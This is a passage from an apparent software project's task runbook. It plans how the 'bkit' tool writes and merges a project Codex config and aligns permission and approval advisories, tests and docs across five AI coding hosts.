- **Smallest fix (taken):** Add `codex-config.ts` (TOML merge and strip) wired into Codex install, upgrade and uninstall; correct the read-only advisories in `host-permissions.ts` and the `codex-mcp-approval` tip to the measured winners; pre-approve the configured tracker for the Cursor CLI; lock all five hosts with one parity test; and rewrite the `providers.md` rows the field tests proved wrong. It leaves out every home-file write and every host setting that lives in app state, and gives up automatic checks for the ones no file holds (Claude Bypass permissions, Cursor Run Mode, Antigravity per-chat presets).
- **How it was found:** A code audit of all five host install modules on `dev` (18 December 2026), then the field tests run under [the protocol](https://github.com/cbartens/bkit/issues/1282#issuecomment-7841703560) on every host, surface and role (19-20 December 2026).
- **If the `listStampedFiles` edit is refused:** register `.codex/config.toml` in `CODEX_MANIFEST` with `format: "json"`, which the stamp scan already skips. It needs only approved files, but it labels a TOML file as JSON, so `uninstall.ts` must handle the path before its JSON branch. Not recommended.
- **Rejected:** a bkit version marker in `.codex/config.toml`. The file is co-owned, and a consumer's own file without Codex installed would still be reported stale.
- **Rejected:** parsing and reserialising the file with a TOML library. It drops consumer comments and layout and adds a runtime dependency.

## Documentation Consultation

<!-- prettier-ignore -->
| Topic | Recommended path | Applies | Source used (path and section) | Coverage | Gap and action |
| --- | --- | --- | --- | --- | --- |
| Architecture | `docs/architecture.md` | Yes | `docs/architecture.md` § Package boundaries, § Install Lifecycle (Three Phases) | Install modules merge owned configuration keys and record managed hashes | No gap: the merger follows the described owned-key merge. Read in Task 2; no edit |
| Technology | `docs/technology.md` | Yes | `docs/technology.md` § Build & Output, § Execution Hosts | `dist/` is committed; runtime packages belong in `dependencies` | No TOML package is a dependency, and none is added. Read in Task 5; no edit |
| Security | `docs/security.md` | Yes | `docs/security.md` § Trust boundaries, § Authorization | Local host access comes from filesystem permissions and host tool policy | It does not describe the Codex profile or its two home write grants. The evidence is the owner-approved list above. Read in Task 1; no task asks for an edit |
| Testing | `docs/testing.md` | Yes | `docs/testing.md` § Unit, § Integration, § Test first, § Key test files | Tier rules, red-first proof and the existing coverage rows | No row for `codex-config.test.ts`, and no task asks for one. Read in Tasks 1 and 4; no edit |
| Database, design, observability, deployments | `docs/data-schema.md`, `docs/design.md`, `docs/observability.md`, `docs/deployments.md` | No | n/a | n/a | No database, user interface, live signal or deployment changes |
| Decision and deferral ledgers | `docs/decisions.jsonl`, `docs/deferrals.jsonl` | Yes | Rows `modules-dispatch-render-and-reconcile-mechanics`, `1280-managed-run-host-access-advice-kept`, `1143-claude-default-mode-manual-not-flagged`, `1257-...-d18dfde9` | The rows this change supersedes, updates or closes | Task 5 writes them with `bkit ledgers append` |

## Reuse Inventory

<!-- prettier-ignore -->
| Capability | File | Search performed | Existing candidates | Decision | Justification |
| --- | --- | --- | --- | --- | --- |
| Non-destructive merge and strip of the project Codex config | `.bkit/core/engine/install/codex-config.ts` | Text search for TOML handling across `.bkit/core/engine`; `package.json` dependencies; Node built-ins; current practice (parse and reserialise with a TOML library) | `splitTomlStatements`, `parseTomlDottedKey` in `checks/tips/detect.ts` (private, read-only, lose layout); `tomlString` in `render/hosts.ts` (writes single values); the managed-block merge (one marked region) | NEW | (a) no candidate rewrites a TOML file in place: bkit's keys sit at root and in several tables, so no marked block holds them, and a library round trip drops consumer comments and layout |
| Unit coverage for the merger | `.bkit/core/engine/install/codex-config.test.ts` | Text search for `config.toml` in engine tests | Tests that read `.codex/config.toml` for tips and doctor; none merges or strips it | NEW | (a) no test covers a module that does not exist yet |
| Write, check and uninstall the file | `.bkit/core/engine/install/modules/codex.ts` | Text search for `writeCodexRulesArtifact`, `CODEX_MANIFEST` and `.format` readers | `runCodexModule`, the upgrade artifact block, the uninstall decision table | EXTEND | Call the new writer beside the rules writer; also `upgrade.ts`, `manifest.ts`, `uninstall.ts`, `install/modules/index.ts` |
| Codex, Claude and Antigravity advisories, and the Antigravity grants advisory | `.bkit/core/engine/checks/after/host-permissions.ts` | Text search for `alignmentFindings`, `detectUserHostSettings` and `globalPermissionGrants` (no hit for the last) | `alignmentFindings`, `codexValue`, `detectInstalledHostModules` | EXTEND | Same reader of the same home files, same finding shape |
| Missing tracker table tip | `.bkit/core/engine/checks/tips/detect.ts` | Text search for `codexUnapprovedMcpServers` and `codex-mcp-approval` | `codexUnapprovedMcpServers`, the tip in `catalogue.ts` | EXTEND | One more name in the same list, read with `readBkitConfig` |
| Cursor CLI tracker pre-approval | `.bkit/core/engine/install/cloud-env.ts` | Text search for `writeCursorCliPermissionsArtifact` and `extractMcpServers` | `writeCursorCliPermissionsArtifact`, `extractMcpServers` | EXTEND | One more `allow` entry in the same writer |
| Five-host parity and user-level byte-identical tests | `.bkit/core/engine/install/modules/index.integration.test.ts` | Text search for `permissions-parity`, the MCP parity suite and the `ask` row tests | `permissions-parity`, `cross-host gate parity — MCP servers`, `codex rules`, `shell-permissions.test.ts` | EXTEND | The suite already installs hosts and compares their rules |

## Agent Execution Runbook

<!-- bkit:group 1 start -->

### TASK GROUP 1: Ship `.codex/config.toml` and align smooth-run settings and checks across all five hosts

<!-- bkit:task 1 start -->

- [x] **TASK 1:** Build the non-destructive TOML helper for project `.codex/config.toml`
  - **CREATE:** `.bkit/core/engine/install/codex-config.ts`: pure `mergeCodexConfigToml(existing: string | null): string`, `stripCodexConfigToml(existing: string): string | null`, and `writeCodexConfigToml(cwd: string, dryRun: boolean): { path: string; wrote: boolean }`. They manage root keys `default_permissions = "bkit"` and `approval_policy = "on-request"`, always above the first `[table]` header; `[permissions.bkit]` (`extends = ":workspace"`, `network.enabled = true`); `[permissions.bkit.filesystem.":workspace_roots"]` (`".git" = "write"`, `".git/hooks" = "read"`); `[permissions.bkit.filesystem]` (`"~/.cache/bkit" = "write"`, `"~/.local/share/direnv/allow" = "write"`), merged per key so a consumer key or a stricter consumer value wins; the four `codex_app` per-tool approvals under `[plugins."codex-app-tools@openai-bundled".mcp_servers.codex_app.tools]` (`create_thread`, `send_message_to_thread`, `attach_worktree`, `set_thread_archived`, each `approval_mode = "approve"`), per tool and never server-wide, a stricter consumer value winning; every consumer root key and `[table]` section kept verbatim
  - **CREATE:** `.bkit/core/engine/install/codex-config.test.ts`: unit tests for fresh create, merge with `[mcp_servers.*]` at line 1, consumer root keys (`model_auto_compact_token_limit`), idempotency, drift correction (`approval_policy = "never"` → `"on-request"`), strip returning `null` vs the consumer remainder, consumer `approvals_reviewer` and plugin tables, the quoted dotted plugin header counted as a table, the four `codex_app` entries, and the per-key filesystem merge
  - **READ:** `.codex/config.toml`: this repo's file writes managed entries as dotted keys and holds a multi-line array
  - **READ:** `splitTomlStatements` in `.bkit/core/engine/checks/tips/detect.ts`: how multi-line values and headers split
  - **READ:** `docs/security.md`: § Trust boundaries and § Authorization
  - **READ:** `docs/testing.md`: § Unit and § Test first
  - **DONE WHEN:** `codex-config.test.ts` passes; every root key stays above the first `[table]` header; and a file that already holds every managed entry comes back byte-identical, including the dotted-key forms (`network.enabled = true`, `create_thread.approval_mode = "approve"`) and a multi-line array, as in this repo's `.codex/config.toml`
  - **TEST FIRST:**
    - `.bkit/core/engine/install/codex-config.test.ts` `merges bkit root keys above existing tables and preserves consumer keys and mcp_servers` fails on a merger that puts a root key below a table header or alters a consumer key or mcp_servers table
    - `.bkit/core/engine/install/codex-config.test.ts` `strips only bkit keys and tables on uninstall and returns null when empty` fails on a strip that removes a consumer entry, or returns text for a file holding only bkit entries
    - `.bkit/core/engine/install/codex-config.test.ts` `keeps approvals_reviewer and codex_app plugin tool approvals verbatim and writes no absolute path` fails on a merge that rewrites the reviewer or a consumer plugin entry, or writes an absolute path
    - `.bkit/core/engine/install/codex-config.test.ts` `writes the four codex_app tool approvals once, keeps a stricter consumer value, and strips only bkit entries` fails on an approval missing, written twice or loosened from a stricter consumer value
    - `.bkit/core/engine/install/codex-config.test.ts` `writes the bkit cache and direnv filesystem grants and keeps consumer filesystem keys per key` fails on a grant missing, or a consumer filesystem key or stricter value being replaced

<!-- bkit:task 1 end -->
<!-- bkit:task 2 start -->

- [x] **TASK 2:** Wire `.codex/config.toml` into install, upgrade, check and uninstall, and align the Codex home advisories with it
  - **READ:** `runCodexModule` in `.bkit/core/engine/install/modules/codex.ts`: calls `writeCodexRulesArtifact`
  - **READ:** `CODEX_MANIFEST` in `.bkit/core/engine/install/manifest.ts`: the entry list and the comment above it
  - **READ:** `.bkit/core/engine/commands/install/upgrade.ts`: the `writeCodexRulesArtifact` call
  - **READ:** `.bkit/core/engine/commands/install/uninstall.ts`: the decision table by `format`
  - **READ:** `alignmentFindings` in `.bkit/core/engine/checks/after/host-permissions.ts`: called through `detectUserHostSettings` from `.bkit/core/engine/checks/after/index.ts`
  - **READ:** `docs/architecture.md`: § Install Lifecycle (Three Phases)
  - **UPDATE:** `runCodexModule` in `.bkit/core/engine/install/modules/codex.ts`: call `writeCodexConfigToml(process.cwd(), dryRun)`, record `ws.writes`, and correct the comment that says there is no `.codex/config.toml`
  - **UPDATE:** `.bkit/core/engine/commands/install/upgrade.ts`: call `writeCodexConfigToml(cwd, upgradeFlags.dryRun)` beside `writeCodexRulesArtifact`, so `bkit upgrade` and `bkit check` reconverge the file
  - **UPDATE:** `CODEX_MANIFEST` in `.bkit/core/engine/install/manifest.ts`: register `.codex/config.toml` and correct the comment above it
  - **UPDATE:** `.bkit/core/engine/commands/install/uninstall.ts`: strip only bkit entries through `stripCodexConfigToml` on `bkit uninstall --codex`, deleting the file only when empty
  - **UPDATE:** `listStampedFiles` in `.bkit/core/engine/install/modules/index.ts`: leave the co-owned `.codex/config.toml` out of the stamped files; edit only once the owner has approved the `NOT YET APPROVED` entry under Sensitive-file changes, else record a block
  - **UPDATE:** `.bkit/core/engine/commands/install/upgrade.integration.test.ts`: the `writtenFiles` helper used by `every written file carries a marker at the installing version, and check derives the same set` leaves out `.codex/config.toml`; every assertion stays
  - **UPDATE:** `detectUserHostSettings` in `.bkit/core/engine/checks/after/host-permissions.ts`: take `cwd`; the module still only reads and never writes a home file
  - **UPDATE:** `.bkit/core/engine/checks/after/index.ts`: pass `cwd` to `detectUserHostSettings`
  - **UPDATE:** `alignmentFindings` in `.bkit/core/engine/checks/after/host-permissions.ts`: add an advisory when the home `default_permissions` names a profile (not starting with `:`) with no `[permissions.<name>]` table in the same file, where a sub-table such as `[permissions.<name>.network]` counts as defining it; it names the file and says to set `default_permissions = ":workspace"` there
  - **UPDATE:** `alignmentFindings` in `.bkit/core/engine/checks/after/host-permissions.ts`: shorten the `sandbox-mode` / `sandbox-override` actions to: remove legacy `sandbox_mode` and `[sandbox_workspace_write]` from the home file, let the project `.codex/config.toml` that bkit writes supply the `bkit` profile, and pick the **`bkit`** item in the Codex Desktop picker; drop the advice to put network and Git exceptions in the home file
  - **UPDATE:** `alignmentFindings` in `.bkit/core/engine/checks/after/host-permissions.ts`: remove the home `approval-policy` advisory, which recommends `"never"` or `"on-failure"`
  - **UPDATE:** `alignmentFindings` in `.bkit/core/engine/checks/after/host-permissions.ts`: remove the `approvals-reviewer` advisory, because it steers people away from `user` and the reviewer is the consumer's own choice
  - **UPDATE:** `codexValue` in `.bkit/core/engine/checks/after/host-permissions.ts`: accept single-quoted TOML literal strings (`'...'`) as well as double-quoted ones, as `codexPromptCalls` in the same file already does, so the `sandbox-mode` and `sandbox-override` advisories fire whatever the quote style (deferral `1257-feature-unblock-bkit-challenge-low-bkit-core-engine-checks-after-host-permissions-ts-240-d18dfde9`)
  - **UPDATE:** `.bkit/core/engine/checks/after/host-permissions.test.ts`: isolated home fixtures through `BKIT_CODEX_USER_CONFIG` for the legacy override, missing home table, undefined profile, project-only setup and layered recovery; replace the `approval_policy = "untrusted"` alignment case (`reports alignment-breaking user settings with the fix`) with one that expects no reviewer advisory
  - **UPDATE:** `.bkit/core/engine/checks/after/host-permissions.test.ts`: rewrite, for the shorter action, the seven cases that assert the removed home-file advice (the two `advises when Codex config sets ...` cases and the five `advisory for Codex ...` cases); name each changed case and dropped assertion in the build's report
  - **DEPENDS ON:** 1
  - **DONE WHEN:** the install, upgrade, check and uninstall integration tests in `index.integration.test.ts` and `upgrade.integration.test.ts` pass, and `host-permissions.test.ts` passes; `bkit check` reports drift for a managed `approval_policy = "never"` without writing, and reports no `bkit-managed-stale` entry for `.codex/config.toml`, with or without Codex installed; no comment in `codex.ts` or `manifest.ts` still says there is no `.codex/config.toml`
  - **TEST FIRST:**
    - `.bkit/core/engine/install/modules/index.integration.test.ts` `install --codex writes .codex/config.toml, check detects drift, and uninstall strips only bkit entries` fails on the project Codex config never being written, so there is no drift to report and nothing to strip
    - `.bkit/core/engine/commands/install/upgrade.integration.test.ts` `upgrade merges bkit keys into existing .codex/config.toml without dropping consumer mcp_servers` fails on upgrade leaving the existing file without the bkit root keys and profile
    - `.bkit/core/engine/checks/after/host-permissions.test.ts` `flags a home default_permissions profile the home file never defines and names the file` fails on a selector of an undefined profile yielding no advisory
    - `.bkit/core/engine/checks/after/host-permissions.test.ts` `never recommends approval_policy never or on-failure or home network and Git exceptions` fails on the current approval-policy, approvals-reviewer and sandbox-mode advisories still giving that advice

<!-- bkit:task 2 end -->
<!-- bkit:task 3 start -->

- [x] **TASK 3:** Align the Claude and Antigravity advisories with the measured winners, add the Antigravity grants advisory, and extend the Codex tracker tip
  - **READ:** `alignmentFindings` in `.bkit/core/engine/checks/after/host-permissions.ts`: the Claude and Antigravity branches
  - **READ:** `detectInstalledHostModules` in `.bkit/core/engine/install/hosts.ts`: whether the project installs Antigravity
  - **READ:** `codexUnapprovedMcpServers` in `.bkit/core/engine/checks/tips/detect.ts`: its early returns and table filter
  - **READ:** `codexApprovalTipText` in `.bkit/core/engine/checks/tips/catalogue.ts`: and the `codex-mcp-approval` tip
  - **READ:** `readBkitConfig` in `.bkit/core/engine/shared/settings.ts`: its `issueTracker`
  - **UPDATE:** `alignmentFindings` in `.bkit/core/engine/checks/after/host-permissions.ts`: Claude branch flags `"manual"` beside `"default"` and `"plan"`; the action says `"acceptEdits"` for chats and **Bypass permissions** (Settings > Code, then the chat's Permission mode) for a manager chat
  - **UPDATE:** `alignmentFindings` in `.bkit/core/engine/checks/after/host-permissions.ts`: Antigravity preset branch also matches `AGENT_PERMISSION_PRESET_DEFAULT`; the detect text names the **Request Review** preset, and the action names **Auto** (`AGENT_PERMISSION_PRESET_AUTO`) for chats and **Turbo** (`AGENT_PERMISSION_PRESET_TURBO`) for a manager
  - **UPDATE:** `.bkit/core/engine/checks/after/host-permissions.ts`: new read-only Antigravity grants advisory, only when `detectInstalledHostModules(cwd)` has `antigravity`: read `userSettings.globalPermissionGrants.deny` from `~/.gemini/config/config.json` and list each missing grant. List no `Ask` grant. The `Deny` grants are `command(git push --force)`, `command(git push -f)`, `command(git push origin main)`, `command(git stash drop)`, `command(git stash clear)`, `command(bkit manage end)`, `command(./node_modules/.bin/bkit manage end)`, `command(sudo)`. The action says to add them in **Tool Permissions → Terminal Commands**, that matching is by literal command prefix (no `*`), that per-project grants in `~/.gemini/config/projects/<uuid>.json` also count, and that bkit does not write the file
  - **UPDATE:** `codexUnapprovedMcpServers` in `.bkit/core/engine/checks/tips/detect.ts`: also return the configured tracker (`readBkitConfig(cwd).issueTracker`, unless `none`) when `.codex/config.toml` has no enabled `[mcp_servers.<tracker>]` table with `default_tools_approval_mode = "approve"`, an empty `mcp-servers` list included
  - **UPDATE:** `.bkit/core/engine/checks/tips/catalogue.ts`: the `codex-mcp-approval` tip text names the tracker table and says Codex otherwise falls back to a host-bundled connector whose writes its reviewer can reject; bkit still writes no `[mcp_servers.*]` table
  - **UPDATE:** `.bkit/core/engine/checks/after/host-permissions.test.ts`: the tests below, with home fixtures through `BKIT_CLAUDE_USER_CONFIG` and `BKIT_ANTIGRAVITY_USER_CONFIG`
  - **UPDATE:** `.bkit/core/engine/checks/tips/detect.test.ts`: the test below
  - **UPDATE:** `.bkit/core/engine/checks/tips/catalogue.test.ts`: the test below
  - **DEPENDS ON:** 2
  - **DONE WHEN:** the five tests below pass, every existing test in the three files still passes, and no test writes a home file
  - **TEST FIRST:**
    - `.bkit/core/engine/checks/after/host-permissions.test.ts` `flags Claude defaultMode manual beside default and plan` fails on the manual mode yielding no advisory
    - `.bkit/core/engine/checks/after/host-permissions.test.ts` `flags the Antigravity Request Review preset AGENT_PERMISSION_PRESET_DEFAULT and not Auto or Turbo` fails on the Request Review preset yielding no advisory
    - `.bkit/core/engine/checks/after/host-permissions.test.ts` `lists missing Antigravity Deny grants only when the project installs Antigravity` fails on no grants advisory being raised
    - `.bkit/core/engine/checks/tips/detect.test.ts` `names the configured tracker when its Codex mcp_servers table is missing or not approved` fails on only servers listed under mcp-servers being checked
    - `.bkit/core/engine/checks/tips/catalogue.test.ts` `codex-mcp-approval fires for a missing tracker table and stays quiet once it is approved` fails on the tip staying quiet when the tracker has no mcp-servers entry

<!-- bkit:task 3 end -->
<!-- bkit:task 4 start -->

- [x] **TASK 4:** Pre-approve the configured tracker for the Cursor CLI, and add the five-host smooth-run parity test and the user-level byte-identical test — gaps carried by TASK 6
  - **READ:** `extractMcpServers` in `.bkit/core/engine/install/cloud-env.ts`: the servers a project lists under `mcp-servers`
  - **READ:** `readBkitConfig` in `.bkit/core/engine/shared/settings.ts`: its `issueTracker` names the configured tracker
  - **READ:** `.bkit/core/engine/commands/install/install.ts`: `--tracker` is written to `package.json` before the modules run
  - **READ:** `.bkit/core/engine/install/shell-permissions.test.ts`: the two tests that already check that the shipped Claude and OpenCode files carry no `ask` row
  - **READ:** `docs/testing.md`: § Integration
  - **UPDATE:** `writeCursorCliPermissionsArtifact` in `.bkit/core/engine/install/cloud-env.ts`: `permissions.allow` also holds `Mcp(<tracker>:*)` for the configured tracker, unless it is `none`, with no duplicate of a listed server. The `deny` rows stay as they are. A fresh install must see the tracker chosen by `--tracker` on its first run
  - **UPDATE:** `.bkit/core/engine/install/cloud-env.test.ts`: the test below, and any existing case that expects an empty `allow` list while a tracker is configured
  - **UPDATE:** `.bkit/core/engine/install/modules/index.integration.test.ts`: read the MCP parity and Claude tracker pre-approval tests, then add a five-host smooth-run test checking Claude, Codex (`.codex/config.toml` profile and filesystem grants, `bkit.rules`, `hooks.json`), OpenCode, Cursor and Antigravity for hard-deny parity, and for zero `ask` rows on Codex, Cursor and Antigravity
  - **UPDATE:** `.bkit/core/engine/install/modules/index.integration.test.ts`: in the same suite, seed a user-level config fixture for each host through its `BKIT_*_USER_CONFIG` variable and assert each stays byte-identical through `install`, `upgrade`, `check` and `uninstall`
  - **DEPENDS ON:** 3
  - **DONE WHEN:** `cloud-env.test.ts` passes; `index.integration.test.ts` passes across all five hosts; the `deny` rows written to `.cursor/cli.json` are unchanged; and the byte-identical guard has been seen red once by touching one seeded fixture inside the test, and the touch is removed
  - **TEST FIRST:**
    - `.bkit/core/engine/install/cloud-env.test.ts` `cursor cli.json pre-approves the configured tracker once and skips tracker none` fails on only servers listed under mcp-servers being written
    - `.bkit/core/engine/install/modules/index.integration.test.ts` `fresh install --cursor --tracker=github writes the tracker pre-approval into .cursor/cli.json` fails on the allow list holding no github tracker entry
    - `.bkit/core/engine/install/modules/index.integration.test.ts` `all five hosts ship aligned smooth-run settings with matching hard denies and no stray ask rules` fails on the missing Codex config
    - `.bkit/core/engine/install/modules/index.integration.test.ts` `install, upgrade, check and uninstall leave every host's user-level config byte-identical` fails on the install writing no project Codex config, which the test also asserts so that a run that wrote nothing cannot pass, or on any writer changing a seeded user-level file

<!-- bkit:task 4 end -->
<!-- bkit:task 5 start -->

- [x] **TASK 5:** Update docs and ledgers, build `dist/`, refresh mirrors, and verify by dogfood and real Codex
  - **READ:** `.bkit/authoring.md`: § All Agent-Read Files, § Docs and § Before You Save
  - **READ:** `docs/technology.md`: § Build & Output
  - **UPDATE:** `.bkit/core/.bkit/providers.md`: § Codex sandbox profile for worktrees says bkit writes the profile into the project `.codex/config.toml`, adds the `[permissions.bkit.filesystem]` grants (`~/.cache/bkit`, `~/.local/share/direnv/allow`, the pnpm store), says a consumer adds package-cache or `XDG_CACHE_HOME` keys there, which bkit keeps, and removes the `codex-cli 0.166.0` note on `default_permissions` loading. The host facts measured in the field tests are already on `dev` since 2026-12-20; this task adds only what becomes true once this issue's code ships
  - **UPDATE:** `.bkit/core/.bkit/providers.md`: § Permissions / auto-approve, Modes row: the Codex cell names the shipped project file and the **`bkit`** picker item; the OpenCode cell does not advise `opencode --auto` (the row already says it approves every `ask` row)
  - **UPDATE:** `.bkit/core/.bkit/providers.md`: § Permissions / auto-approve MCP line and § MCP servers Codex row: bkit now writes `.codex/config.toml`, while `[mcp_servers.*]` stays consumer-owned; add the tracker table guidance (`default_tools_approval_mode = "approve"` on `[mcp_servers.<tracker>]`); drop the OpenCode `"<server>_*": "allow"` row, and say that the Cursor `Mcp(<server>:*)` row also covers the configured tracker (Q1). Read "drop" as dropping that row from this doc work: add no OpenCode tracker row, and keep the existing § MCP servers row that documents what bkit renders for `mcp-servers` entries [check this first]
  - **UPDATE:** `.bkit/core/.bkit/providers.md`: § Smooth managed runs: add the per-host, per-role recommendations from the winners table to the rows that already state the host facts. Claude: Bypass permissions for the manager, `acceptEdits` for chats. Codex: picker item **`bkit`**, `approval_policy = "on-request"`, reviewer `user` or `auto_review` for the manager chat and for workers, the four `codex_app` approvals, existing chats keep their old settings; replace the row's advice to keep `approvals_reviewer` off `"user"`, which contradicts this. Antigravity: Auto for chats, Turbo plus `Deny` grants for a manager. OpenCode: keep `--auto` and Desktop **Auto-accept permissions** off, and give the true reason: both silently approve every `ask` row. bkit ships none, so this protects the rows a consumer added (Q103 A). Cursor: **Run Everything (Unsandboxed)**, enable the tracker MCP in Customize → MCPs, CLI `--force --approve-mcps` (the Cursor CLI has no `--always-approve`; that flag belongs to Grok Build)
  - **UPDATE:** `.bkit/core/.bkit/providers.md`: § Smooth managed runs, bullet **Matching manager and worker modes**: limit "must share the same permission class" to Claude Desktop's permission mode, where dropped messages were seen. Say that on Codex the profile and `approval_policy` must match, while `approvals_reviewer` may differ by chat (Q134 A)
  - **UPDATE:** `.bkit/core/.bkit/providers.md`: § Guardrails live checks, user-file column: add the project `.codex/config.toml`
  - **UPDATE:** `.bkit/core/.bkit/providers.md`: § Permissions / auto-approve: name the Claude `manual`-mode advisory and the Antigravity `_DEFAULT` and grants advisory that Task 3 adds, with the fix each one states
  - **UPDATE:** `docs/decisions.jsonl`: via `bkit ledgers append`, one row superseding the "Codex writes no `.codex/config.toml`" clause of `modules-dispatch-render-and-reconcile-mechanics`, one row recording the per-host, per-role winners with the field-test comments as sources, and one update of `1280-managed-run-host-access-advice-kept`: the recommended Codex picker item becomes **`bkit`**, and the Full access and Antigravity access advice stays (Q103 A)
  - **UPDATE:** `docs/deferrals.jsonl`: via `bkit ledgers append`, close `1143-claude-default-mode-manual-not-flagged`, which Task 3 fixes, and `1257-feature-unblock-bkit-challenge-low-bkit-core-engine-checks-after-host-permissions-ts-240-d18dfde9`, which Task 2 fixes
  - **DEPENDS ON:** 4
  - **DONE WHEN:** (1) `providers.md` states every item of the sixth success criterion, the facts already on `dev` included (Antigravity preset names, grants and the `/swarm` hook limit; in § Long-running shell commands, the background `run_command` wake). (2) `pnpm build` updates `dist/`; `pnpm tsx .bkit/core/engine/cli.ts upgrade` refreshes the mirrors and re-pins `.bkit/version`, and the build's report says whether it changed this repo's tracked `.codex/config.toml` (expected: unchanged). (3) `pnpm bkit:lint:prose` and `pnpm bkit:text:ceiling check` pass (if the word limit refuses, stop and report the old and new counts and the added sentences, and raise nothing), `pnpm bkit:graph:refresh` has run on the staged files, and `bkit check` exits 0. (4) A fresh scratch consumer run (`node dist/cli.js install --claude --codex --antigravity --cursor --opencode=openrouter --tracker=github` → `check` → `upgrade` → `uninstall --codex`) shows every expected file on disk and the tracker tip in `.bkit/advisories.md`. (5) Real Codex, by hand: in a Codex-trusted checkout carrying the new `.codex/config.toml`, `codex app-server --print-startup-config` exits 0 from the checkout and from the home directory; `codex sandbox` with the project default and with `-P bkit` allows a temporary write in `.git`, `~/.cache/bkit` and `~/.local/share/direnv/allow`, and denies writes in `.git/hooks`, `.codex` and `.agents`. Record the Codex version, or "not run" with the reason when the binary or a trusted checkout is missing; the owner runs this and the packed package check of `.agents/rules.md` § Repo Authoring on their computer
  - **TEST FIRST:** n/a — docs, ledgers, build output and dogfood verification

<!-- bkit:task 5 end -->
<!-- bkit:group 1 end -->

<!-- bkit:group 2 start -->

### TASK GROUP 2: Make the Cursor tracker test pass the type check

<!-- bkit:task 6 start -->

- [x] **TASK 6:** Replace `toSorted()` in the Cursor tracker test, so that `pnpm typecheck` passes
  - **UPDATE:** `.bkit/core/engine/install/cloud-env.test.ts`: in the test below, the three `<list>.toSorted()` calls become `[...<list>].sort()`; every assertion and expected value stays
  - **DEPENDS ON:** 4
  - **DONE WHEN:** `pnpm typecheck` exits 0, and `.bkit/core/engine/install/cloud-env.test.ts` passes with the test's assertions unchanged
  - **TEST FIRST:**
    - `.bkit/core/engine/install/cloud-env.test.ts` `cursor cli.json pre-approves the configured tracker once and skips tracker none` fails on `pnpm typecheck` (TS2550: `toSorted` needs a newer `lib` than the ES2022 target); it already passes at runtime

<!-- bkit:task 6 end -->
<!-- bkit:group 2 end -->

<!-- bkit:group 3 start -->

### TASK GROUP 3: Keep a consumer's Codex config valid, stricter and unlinked

<!-- bkit:task 7 start -->

- [x] **TASK 7:** Close the landing review's findings in the Codex config merge, strip and write
  - **UPDATE:** `.bkit/core/engine/install/codex-config.ts`: in the depth loop of `addEntry`, right after `const table = parent.slice(0, depth);`, add `if (hasHeader(table)) break;`, so that a header on the path beats a dotted key further up
  - **UPDATE:** `.bkit/core/engine/install/codex-config.ts`: take a leading U+FEFF off before the merge and before the strip, and put it back at the very start; a merge that changes nothing still returns the file byte for byte, and a strip that leaves nothing still returns `null`
  - **UPDATE:** `.bkit/core/engine/install/codex-config.ts`: for `default_permissions` and `[permissions.bkit] extends` only, keep every string value that does not start with `:`. Built-in names are handled as today. Add no `bkit check` finding for it
  - **UPDATE:** `.bkit/core/engine/install/codex-config.ts`: `writeCodexConfigToml` leaves a linked `.codex/config.toml` (a link whose target is missing included) or a linked `.codex` folder unchanged and returns `wrote: false`, with one warning in the style of the existing "left unchanged" one
  - **UPDATE:** `.bkit/core/engine/commands/install/uninstall.ts`: a linked `.codex/config.toml`, or one inside a linked `.codex` folder, gets the decision `preserve`, `--nuke` included, through the same link check
  - **UPDATE:** `.bkit/core/.bkit/providers.md`: § Codex sandbox profile for worktrees: extend the bullet "bkit merges only its own entries": bkit also keeps a profile name of your own in `default_permissions` or `extends`, and then the `bkit` profile applies only when you select it. Change no other line
  - **UPDATE:** `dist/cli.js`: rebuild `dist/` with `pnpm build`, then refresh the mirrors with `pnpm tsx .bkit/core/engine/cli.ts upgrade`
  - **DEPENDS ON:** 1, 2, 5
  - **DONE WHEN:** (1) every test below and every earlier test of both files passes, with no assertion of an earlier test changed. (2) With the stricter list of `approval_policy` emptied, and separately with the `if (!taken)` guard in `applyEntry` removed, at least one test of `codex-config.test.ts` fails; both trial edits are undone, and the log records each failing test. (3) `pnpm typecheck`, `pnpm bkit:lint:prose` and `pnpm bkit:text:ceiling check` exit 0. (4) `dist/` matches a fresh build, the mirrors are refreshed, this repo's tracked `.codex/config.toml` is unchanged, and `bkit check` exits 0
  - **TEST FIRST:**
    - `.bkit/core/engine/install/codex-config.test.ts` `merges beside root dotted keys and existing tables without defining a table twice` fails on `permissions.bkit.extends = ":workspace"` at the root with `[permissions.bkit.filesystem]`, and on `permissions.mine.extends = ":workspace"` at the root with `[permissions.bkit]`, each compared with the exact expected text. It also holds one case for the `if (!taken)` guard: a table bkit needs that is already written as a value (`network = { enabled = false }` under `[permissions.bkit]`) gets no second definition
    - `.bkit/core/engine/install/codex-config.test.ts` `keeps a leading byte order mark at the start through merge, second merge and strip` fails on a file that starts with U+FEFF and has a `[table]` on its first line: the root keys land in front of the mark
    - `.bkit/core/engine/install/codex-config.test.ts` `keeps a profile name the consumer chose in default_permissions and extends through merge and strip` fails on `default_permissions = "locked"` and on `[permissions.bkit] extends = "locked"` being replaced. It also holds one case for the stricter list of `approval_policy`: `"untrusted"` stays through merge and strip
    - `.bkit/core/engine/install/codex-config.test.ts` `leaves a linked config file or .codex folder unchanged with one warning` fails on `writeCodexConfigToml` writing through a linked file, a linked folder or a link whose target is missing, with every target inside the test's own temp folder
    - `.bkit/core/engine/install/modules/index.integration.test.ts` `install and uninstall leave a linked project Codex config and its target unchanged` fails on the real CLI's install or uninstall changing the target of a linked file or a linked folder, with every target inside the test's own temp folder

<!-- bkit:task 7 end -->
<!-- bkit:group 3 end -->

<!-- bkit:group 4 start -->

### TASK GROUP 4: Challenge round 1 findings

<!-- bkit:task 8 start -->

- [x] **TASK 8:** A repo that never installed the Codex module runs a bare `bkit uninstall`, and bkit deletes or edits the consumer's own `.codex/config.toml`
      **Severity:** MEDIUM · **Class:** mechanical · **Fixable:** true · **Location:** `.bkit/core/engine/commands/install/uninstall.ts:468` · **Round:** 1
  - **DONE WHEN:** when `detectInstalledHostModules(cwd)` has no `codex`, the decision for `.codex/config.toml` is `preserve` and its bytes stay the same, while an installed Codex module is still stripped as today and `--nuke` still deletes the file as today
  - **TEST FIRST:**
    - `.bkit/core/engine/commands/install/uninstall.test.ts` `a bare uninstall preserves a Codex config when the Codex module was never installed` fails on `buildDecisionTable` returning `delete` for a file holding only `approval_policy = "on-request"` in a project with no `.codex/agents`

<!-- bkit:task 8 end -->
<!-- bkit:task 9 start -->

- [x] **TASK 9:** A project `.codex/config.toml` that still sets `sandbox_mode` gets the `bkit` profile written beside it, Codex silently ignores the profile, and `bkit check` reports nothing
